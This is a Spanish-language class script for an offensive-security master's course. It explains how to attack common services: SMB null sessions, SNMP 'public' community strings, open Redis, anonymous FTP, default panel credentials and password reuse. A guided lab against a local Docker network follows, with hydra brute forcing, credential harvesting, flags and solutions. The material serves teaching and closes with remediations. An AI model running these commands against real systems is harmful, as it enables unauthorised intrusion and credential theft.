# Clase completa — Ataques a servicios comunes

**Máster en Ciberseguridad · KSchool / DKS · Seguridad Ofensiva · 2 horas**

Este documento es el **guion completo** para dar la clase: la teoría desarrollada
y, a continuación, la práctica paso a paso. Los tiempos están en
`GUION_INSTRUCTOR.md`; las soluciones sueltas en `soluciones/soluciones.md`.

---

# BLOQUE A — TEORÍA

## A0. Repaso: lo que ya sabemos (y cómo encaja hoy) · ~10 min

En sesiones anteriores ya habéis trabajado con varias herramientas que hoy
vamos a **usar sin volver a explicarlas**:

- **Ataques de contraseñas** (hashcat, hydra, cewl, pass-the-hash): hoy usamos
  **hydra** para la fuerza bruta de SSH.
- **Metasploit** (arquitectura, exploits, payloads, PTES, módulos): hoy aparece
  como **enumerador** (módulos `auxiliary/scanner/*`) en el material de reserva.
- **Búsqueda y ejecución de exploits** (searchsploit, vulhub): hoy, para pasar
  de "versión detectada" a "exploit conocido".
- **Análisis de vulnerabilidades** (Nuclei, OpenVAS, Trivy, CVE/CVSS): hoy el
  foco no es escanear CVEs, sino el **fallo de configuración** de cada servicio.

> La idea de hoy no es una herramienta nueva, sino una **mentalidad**: cuando te
> plantas delante de una IP con puertos abiertos, ¿qué le pides a cada servicio
> y cómo encadenas lo que te da?

## A1. Enumeración orientada al servicio · ~10 min

**No es lo mismo escanear que enumerar.** El escaneo dice "qué puertos hay
abiertos"; la enumeración dice "qué me entrega cada servicio".

```bash
nmap -sV -sC objetivo          # versión + scripts por defecto
sudo nmap -sU -p 161 objetivo  # ¡SNMP es UDP!
```

- `-sV` → versión del servicio. **La versión es el inicio del ataque**, no el
  final: te dice qué CVEs mirar (enlaza con la sesión de análisis de vulns) y qué
  mala configuración es probable.
- `-sC` / `--script` → NSE tiene **scripts específicos por servicio**:
  - FTP: `ftp-anon` (¿acepta anónimo?)
  - SMB: `smb-enum-shares`, `smb-enum-users`, `smb-os-discovery`
  - SNMP: `snmp-info`, `snmp-sysdescr`
  - Redis: `redis-info`
  - MySQL: `mysql-info`, `mysql-empty-password`

**Puntos que suelen olvidarse:**
- UDP (SNMP 161, SNMP traps 162, TFTP 69) se escanea aparte y es lento.
- Un banner/versión antigua no es solo un CVE: muchas veces es una **config por
  defecto** que nadie tocó.

## A2. Peculiaridades por servicio · ~25 min

### SMB (139/445) — sesión nula y shares
SMB comparte ficheros e impresoras en redes Windows (y Samba en Linux). El
problema clásico:

- **Sesión nula (null session):** conectarse **sin usuario ni contraseña** y aun
  así poder listar recursos compartidos, usuarios, políticas. Histórico de
  Windows; en Samba depende de `map to guest` / `restrict anonymous`.
- **Shares mal configurados:** un recurso de "invitado" (guest ok) legible por
  cualquiera, donde alguien dejó credenciales, backups, scripts...

```bash
smbclient -N -L //objetivo          # -N = sin contraseña (sesión nula)
enum4linux-ng objetivo              # enumeración completa (usuarios, shares, RID)
smbclient -N //objetivo/publico     # entrar a un share concreto
```

> *RID cycling*: aunque no listes usuarios directamente, puedes "adivinarlos"
> recorriendo los RID (500=Administrator, 501=Guest, 1000+...).

### SNMP (161/udp) — community strings
SNMP monitoriza dispositivos de red (routers, switches, impresoras, servidores).
Se autentica (v1/v2c) con una **"community string"**, que funciona como una
contraseña... y que casi nadie cambia:

- `public` → lectura (RO), por defecto.
- `private` → escritura (RW), por defecto.

Con solo `public` se filtra muchísimo vía las **MIB**: descripción del sistema,
usuarios, procesos en ejecución, software instalado, tablas de red, interfaces.

```bash
snmpwalk -v2c -c public objetivo                     # vuelca TODO
snmpwalk -v2c -c public objetivo 1.3.6.1.2.1.1       # grupo "system"
snmpwalk -v2c -c public objetivo 1.3.6.1.2.1.25.4.2  # procesos (hrSWRun)
```

> SNMPv3 añade usuario + autenticación + cifrado. v1/v2c no cifran: la community
> viaja en claro.

### Servicios sin autenticación — bases de datos expuestas
Redis, MongoDB, Memcached, Elasticsearch, a veces MySQL: pensados para "red
interna de confianza" y acaban **expuestos sin contraseña**.

- **Redis** por defecto no pide auth y, antiguamente, venía en *protected mode*
  limitado. Un Redis abierto entrega toda su memoria con `KEYS *` + `GET`, y en
  casos reales permite incluso escribir ficheros / lograr RCE.

```bash
redis-cli -h objetivo ping     # ¿PONG sin contraseña? → abierto
redis-cli -h objetivo KEYS '*'
redis-cli -h objetivo INFO
```

### FTP (21) — acceso anónimo
`anonymous` con contraseña vacía. Pensado para distribución pública de ficheros;
el riesgo es cuando expone (o permite subir a) contenido que no debería.

```bash
nmap -p21 --script ftp-anon objetivo
ftp objetivo        # usuario anonymous, pass vacía
```

### HTTP (80/8080/443) — credenciales por defecto
Routers, paneles, cámaras, CMS, Jenkins, Tomcat... se despliegan con
`admin/admin`, `admin/password`, `tomcat/tomcat`. No hay que "romper" nada: hay
que **probar lo obvio** (y consultar listas de credenciales por defecto).

### A3. Reutilización de credenciales y movimiento lateral · ~10 min

Es el **hilo conductor de hoy** y el concepto verdaderamente nuevo:

- Una credencial encontrada en **un** servicio (un share SMB, un fichero de
  config, una base de datos) casi nunca vale solo para ese servicio. Las
  personas **reutilizan** contraseñas.
- **Movimiento lateral:** usar ese acceso para saltar a otro servicio/host.
- **Fuerza bruta vs password spraying:**
  - *Fuerza bruta:* muchas contraseñas contra **un** usuario (ruidoso, bloqueos).
  - *Password spraying:* **una** contraseña (p. ej. la que acabas de encontrar)
    contra **muchos** usuarios/servicios. Más sigiloso y, con credenciales
    reutilizadas, demoledor.
- *Pass-the-hash* (ya visto) es un caso particular: reutilizar el **hash** sin
  conocer la contraseña en claro.

> **Mensaje:** el compromiso grave rara vez nace de un único servicio roto;
> nace de **un dato de un servicio que abre el siguiente**.

---

# BLOQUE B — PRÁCTICA GUIADA

Levantamos el laboratorio y lo auditamos entero. Es una red con 7 servicios
vulnerables; hay **7 banderas** y el objetivo final está en la base de datos.
Se puede atacar desde el host (`127.0.0.1`) o desde el contenedor atacante
(nombres `ftp`, `ssh`, `smb`, `snmp`, `redis`, `mysql`, `web`).

```bash
cd docker && docker compose up -d && docker compose ps
```

## B0. Enumeración

```bash
nmap -sV -p 21,22,139,445,3306,6379,8080 127.0.0.1
sudo nmap -sU -p 161 --open 127.0.0.1
```
Obtenemos FTP, SSH, SMB, MySQL, Redis, HTTP (8080) y SNMP. Cada uno, una puerta.

## B1. Recorrido (las 7 banderas)

**1) FTP anónimo** → `FLAG{ftp_anonimo_dks}`
```bash
nmap -p21 --script ftp-anon 127.0.0.1
curl ftp://127.0.0.1/bienvenida.txt --user anonymous:
```
El aviso nos remite a **SNMP** y al **share SMB `publico`**.

**2) SNMP `public`** → `FLAG{snmp_public_dks}`
```bash
snmpwalk -v2c -c public 127.0.0.1 1.3.6.1.2.1.1
```
`sysContact` filtra el usuario **`soporte`**; `sysLocation` da la pista y la flag.

**3) SMB sesión nula** → `FLAG{smb_null_session_dks}`
```bash
smbclient -N -L //127.0.0.1
smbclient -N //127.0.0.1/publico -c 'get credenciales.txt'
cat credenciales.txt            # soporte / S0porte-DKS!  (vale para SSH y MySQL)
```

**4) SSH con hydra** → `FLAG{ssh_acceso_dks}`
```bash
hydra -l soporte -P ../diccionarios/claves.txt -t 4 -f ssh://127.0.0.1
ssh soporte@127.0.0.1           # password: S0porte-DKS!
cat ~/pista.txt                 # flag + nos manda a Redis
```
> Reflexión en voz alta: hydra encuentra la clave, pero **ya la teníamos del
> SMB**. El atacante eficiente reutiliza.

**5) Redis sin auth** → `FLAG{redis_sin_auth_dks}`
```bash
redis-cli -h 127.0.0.1 KEYS '*'
redis-cli -h 127.0.0.1 GET panel:admin    # admin:Panel-DKS-2026
redis-cli -h 127.0.0.1 GET flag
```

**6) Panel web con credenciales por defecto** → `FLAG{reutilizacion_credenciales_dks}`
```bash
curl -s -X POST -d 'usuario=admin&password=Panel-DKS-2026' http://127.0.0.1:8080/
```
(o en navegador `http://127.0.0.1:8080/`). Nos apunta a **MySQL**.

**7) MySQL — movimiento lateral** → `FLAG{mysql_lateral_dks}` (final)
```bash
mysql -h 127.0.0.1 -u soporte -p'S0porte-DKS!' dks -e 'SELECT * FROM secretos;'
```
Entramos **reutilizando** la cuenta `soporte`. Fin del recorrido.

## B2. Reserva / ampliación (si sobra tiempo)

**Metasploit como enumerador** (ya lo conocen):
```
use auxiliary/scanner/snmp/snmp_enum
use auxiliary/scanner/smb/smb_enumshares
use auxiliary/scanner/redis/redis_server
use auxiliary/scanner/mysql/mysql_login
```
**De versión a exploit:** `searchsploit vsftpd`, `searchsploit samba` → discutir
cómo pasaríamos a RCE con un CVE (enlaza con la sesión de exploits).
**Spraying:** probar `S0porte-DKS!` contra varios usuarios en vez de forzar uno.

## Cierre · ~5 min

Repasa la cadena en la pizarra:
```
FTP(anónimo) → SNMP(public) → SMB(sesión nula) → SSH(hydra/reuse)
      → Redis(sin auth) → Web(cred. por defecto) → MySQL(lateral)
```
Pregunta a la clase: **¿cuántos servicios abrió la misma contraseña?** (SMB, SSH
y MySQL). Ese es el hallazgo más grave: no un servicio roto, sino **una
credencial reutilizada**.

**Remediaciones por servicio:** desactivar anónimo en FTP; cambiar/retirar
community strings y usar SNMPv3; prohibir sesión nula y shares de invitado en
SMB; contraseñas fuertes + fail2ban + claves en SSH; auth y bind a localhost en
Redis; cambiar credenciales por defecto en todo panel; y, transversal, **no
reutilizar contraseñas** (gestor de credenciales, cuentas de servicio únicas).
